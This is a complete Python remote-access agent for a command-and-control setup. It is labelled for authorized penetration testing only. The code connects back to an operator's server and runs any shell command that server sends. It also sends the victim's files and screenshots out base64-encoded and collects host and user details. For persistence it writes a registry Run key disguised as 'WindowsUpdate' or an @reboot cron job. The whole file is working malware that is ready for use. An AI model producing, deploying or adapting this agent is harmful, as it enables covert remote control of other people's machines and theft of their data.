#!/usr/bin/env python3
"""
C2 Agent - Connects back to C2 Server
FOR AUTHORIZED PENETRATION TESTING ONLY

Usage: python c2_agent.py <server_ip> [--port 8080]
"""
import socket
import subprocess
import json
import os
import sys
import platform
import time
import base64
import getpass

class C2Agent:
    def __init__(self, server_host, server_port=8080):
        self.server_host = server_host
        self.server_port = server_port
        self.socket = None
        self.running = True
        self.reconnect_delay = 5
        
    def get_system_info(self):
        """Gather system information"""
        return {
            'hostname': platform.node(),
            'user': getpass.getuser(),
            'os': f"{platform.system()} {platform.release()}",
            'arch': platform.machine(),
            'python': platform.python_version(),
            'cwd': os.getcwd()
        }
        
    def connect(self):
        """Connect to C2 server"""
        while self.running:
            try:
                self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.socket.connect((self.server_host, self.server_port))
                
                # Send system info
                info = self.get_system_info()
                self.socket.send(json.dumps(info).encode())
                
                return True
                
            except Exception as e:
                time.sleep(self.reconnect_delay)
                
        return False
        
    def execute_shell(self, command):
        """Execute shell command and return output"""
        try:
            if platform.system() == 'Windows':
                result = subprocess.run(
                    command,
                    shell=True,
                    capture_output=True,
                    text=True,
                    timeout=60
                )
            else:
                result = subprocess.run(
                    command,
                    shell=True,
                    capture_output=True,
                    text=True,
                    timeout=60
                )
            
            output = result.stdout + result.stderr
            return output if output else "[No output]"
            
        except subprocess.TimeoutExpired:
            return "[Command timed out]"
        except Exception as e:
            return f"[Error: {e}]"
            
    def download_file(self, filepath):
        """Read file and return base64 encoded content"""
        try:
            with open(filepath, 'rb') as f:
                content = f.read()
            encoded = base64.b64encode(content).decode()
            return f"[FILE_START]{encoded}[FILE_END]"
        except Exception as e:
            return f"[Error: {e}]"
            
    def upload_file(self, destination, content_b64):
        """Write base64 decoded content to file"""
        try:
            content = base64.b64decode(content_b64)
            with open(destination, 'wb') as f:
                f.write(content)
            return f"[+] File written to {destination}"
        except Exception as e:
            return f"[Error: {e}]"
            
    def change_directory(self, path):
        """Change current working directory"""
        try:
            os.chdir(path)
            return f"Changed directory to: {os.getcwd()}"
        except Exception as e:
            return f"[Error: {e}]"
            
    def list_directory(self, path='.'):
        """List directory contents"""
        try:
            items = os.listdir(path)
            output = []
            for item in items:
                full_path = os.path.join(path, item)
                if os.path.isdir(full_path):
                    output.append(f"[DIR]  {item}/")
                else:
                    size = os.path.getsize(full_path)
                    output.append(f"[FILE] {item} ({size} bytes)")
            return '\n'.join(output) if output else "[Empty directory]"
        except Exception as e:
            return f"[Error: {e}]"
            
    def list_processes(self):
        """List running processes"""
        if platform.system() == 'Windows':
            return self.execute_shell('tasklist')
        else:
            return self.execute_shell('ps aux')
            
    def take_screenshot(self):
        """Take screenshot (requires pillow)"""
        try:
            from PIL import ImageGrab
            import io
            
            screenshot = ImageGrab.grab()
            buffer = io.BytesIO()
            screenshot.save(buffer, format='PNG')
            encoded = base64.b64encode(buffer.getvalue()).decode()
            return f"[SCREENSHOT]{encoded}[/SCREENSHOT]"
        except ImportError:
            return "[Error: PIL/Pillow not installed]"
        except Exception as e:
            return f"[Error: {e}]"
            
    def handle_command(self, cmd_data):
        """Handle command from server"""
        try:
            cmd = json.loads(cmd_data)
            action = cmd.get('action', '')
            args = cmd.get('args', [])
            
            if action == 'shell':
                command = ' '.join(args) if args else ''
                return self.execute_shell(command)
                
            elif action == 'sysinfo':
                info = self.get_system_info()
                return json.dumps(info, indent=2)
                
            elif action == 'pwd':
                return os.getcwd()
                
            elif action == 'cd':
                path = args[0] if args else os.path.expanduser('~')
                return self.change_directory(path)
                
            elif action in ['ls', 'dir']:
                path = args[0] if args else '.'
                return self.list_directory(path)
                
            elif action == 'download':
                if not args:
                    return "[Error: No file path specified]"
                return self.download_file(args[0])
                
            elif action == 'upload':
                if len(args) < 2:
                    return "[Error: Usage: upload <local_file> <remote_dest>]"
                # Note: In real implementation, server would send file content
                return "[Upload handled by server]"
                
            elif action == 'ps':
                return self.list_processes()
                
            elif action == 'screenshot':
                return self.take_screenshot()
                
            elif action == 'persist':
                return self.install_persistence()
                
            else:
                # Treat as shell command
                return self.execute_shell(cmd_data)
                
        except json.JSONDecodeError:
            # Not JSON, treat as raw shell command
            return self.execute_shell(cmd_data)
        except Exception as e:
            return f"[Error: {e}]"
            
    def install_persistence(self):
        """Install persistence mechanism - USE WITH CAUTION"""
        try:
            if platform.system() == 'Windows':
                # Registry run key
                script_path = os.path.abspath(sys.argv[0])
                cmd = f'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v WindowsUpdate /t REG_SZ /d "python {script_path} {self.server_host} --port {self.server_port}" /f'
                return self.execute_shell(cmd)
            else:
                # Cron job
                script_path = os.path.abspath(sys.argv[0])
                cron_cmd = f"@reboot python3 {script_path} {self.server_host} --port {self.server_port}"
                cmd = f'(crontab -l 2>/dev/null; echo "{cron_cmd}") | crontab -'
                return self.execute_shell(cmd)
        except Exception as e:
            return f"[Error: {e}]"
            
    def run(self):
        """Main agent loop"""
        while self.running:
            if not self.connect():
                continue
                
            try:
                while self.running:
                    # Receive command
                    self.socket.settimeout(300)  # 5 min heartbeat
                    data = self.socket.recv(4096)
                    
                    if not data:
                        break
                        
                    # Handle command
                    response = self.handle_command(data.decode())
                    
                    # Send response
                    self.socket.send(response.encode())
                    
            except socket.timeout:
                # Send heartbeat
                try:
                    self.socket.send(b'[heartbeat]')
                except:
                    break
            except Exception as e:
                pass
                
            # Reconnect
            try:
                self.socket.close()
            except:
                pass
            time.sleep(self.reconnect_delay)

def main():
    import argparse
    parser = argparse.ArgumentParser(description="C2 Agent - FOR AUTHORIZED USE ONLY")
    parser.add_argument('server', help='C2 server IP address')
    parser.add_argument('--port', type=int, default=8080, help='C2 server port (default: 8080)')
    
    args = parser.parse_args()
    
    agent = C2Agent(args.server, args.port)
    agent.run()

if __name__ == "__main__":
    main()
